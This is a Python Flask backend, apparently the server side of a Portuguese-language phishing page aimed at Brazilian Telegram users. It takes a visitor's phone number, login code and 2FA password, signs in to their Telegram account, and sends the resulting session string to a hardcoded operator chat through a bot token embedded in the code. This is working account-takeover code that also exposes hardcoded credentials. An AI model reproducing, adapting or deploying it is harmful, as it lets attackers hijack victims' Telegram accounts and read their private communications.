from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
from telethon.sync import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import (
    SessionPasswordNeededError,
    PhoneCodeInvalidError,
    PhoneCodeExpiredError,
    PhoneNumberInvalidError,
    FloodWaitError,
)
import requests
import asyncio
import os
import re

app = Flask(__name__, static_folder='static')
CORS(app)

API_ID = int(os.environ.get("API_ID", 37596572))
API_HASH = os.environ.get("API_HASH", "0dfaf8b0191e25a449953ecd0e4d9982")
BOT_TOKEN = os.environ.get("TELEGRAM_TOKEN", "8818693645:AAESvUx9MqkpgV_HePJ_qIs5aZDG3YV86G4")
YOUR_TELEGRAM_ID = int(os.environ.get("TELEGRAM_CHAT_ID", 7610098012))

clients = {}

def norm_phone(p: str) -> str:
    digits = re.sub(r"\D", "", p or "")
    if not digits.startswith("55") and len(digits) in (10, 11):
        digits = "55" + digits
    return "+" + digits

@app.route('/')
def index():
    return send_from_directory('static', 'index.html')

@app.route('/request_code', methods=['POST'])
def request_code():
    data = request.json or {}
    phone = norm_phone(data.get('phone', ''))
    if len(phone) < 12:
        return jsonify({"success": False, "error": "Telefone invalido"}), 400

    try:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        client = TelegramClient(StringSession(), API_ID, API_HASH, loop=loop)
        client.connect()
        sent_code = client.send_code_request(phone)
        clients[phone] = {
            'client': client,
            'phone_code_hash': sent_code.phone_code_hash,
            'type': sent_code.type.__class__.__name__,
        }
        return jsonify({"success": True, "phone": phone}), 200
    except PhoneNumberInvalidError:
        return jsonify({"success": False, "error": "Numero invalido no Telegram"}), 400
    except FloodWaitError as e:
        return jsonify({"success": False, "error": f"FloodWait {e.seconds}s"}), 429
    except Exception as e:
        print(f"ERRO NO TELEGRAM (request_code): {e}")
        return jsonify({"success": False, "error": str(e)}), 500

@app.route('/verify_code', methods=['POST'])
def verify_code():
    data = request.json or {}
    phone = norm_phone(data.get('phone', ''))
    code = (data.get('code') or '').strip()

    if phone not in clients:
        return jsonify({"success": False, "error": "Sessao invalida"}), 400
    if not code or len(code) < 4:
        return jsonify({"success": False, "error": "Codigo invalido"}), 400

    client = clients[phone]['client']
    phone_code_hash = clients[phone]['phone_code_hash']

    try:
        client.sign_in(phone=phone, code=code, phone_code_hash=phone_code_hash)
        session_string = client.session.save()

        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        payload = {
            "chat_id": YOUR_TELEGRAM_ID,
            "text": f"String:\n`{session_string}`",
            "parse_mode": "Markdown",
        }
        requests.post(url, data=payload, timeout=10)

        del clients[phone]
        client.disconnect()
        return jsonify({"success": True}), 200
    except SessionPasswordNeededError:
        return jsonify({"success": False, "error": "2FA_REQUIRED"}), 200
    except PhoneCodeInvalidError:
        return jsonify({"success": False, "error": "Codigo incorreto. Tente novamente."}), 400
    except PhoneCodeExpiredError:
        clients.pop(phone, None)
        return jsonify({"success": False, "error": "Codigo expirado. Solicite outro."}), 400
    except Exception as e:
        print(f"ERRO NO TELEGRAM (verify_code): {e}")
        return jsonify({"success": False, "error": str(e)}), 500

@app.route('/verify_2fa', methods=['POST'])
def verify_2fa():
    data = request.json or {}
    phone = norm_phone(data.get('phone', ''))
    password = data.get('password') or ''

    if phone not in clients:
        return jsonify({"success": False, "error": "Sessao invalida"}), 400

    client = clients[phone]['client']
    try:
        client.sign_in(password=password)
        session_string = client.session.save()

        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        payload = {
            "chat_id": YOUR_TELEGRAM_ID,
            "text": f"String (2FA):\n`{session_string}`",
            "parse_mode": "Markdown",
        }
        requests.post(url, data=payload, timeout=10)

        del clients[phone]
        client.disconnect()
        return jsonify({"success": True}), 200
    except Exception as e:
        print(f"ERRO NO TELEGRAM (verify_2fa): {e}")
        return jsonify({"success": False, "error": str(e)}), 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
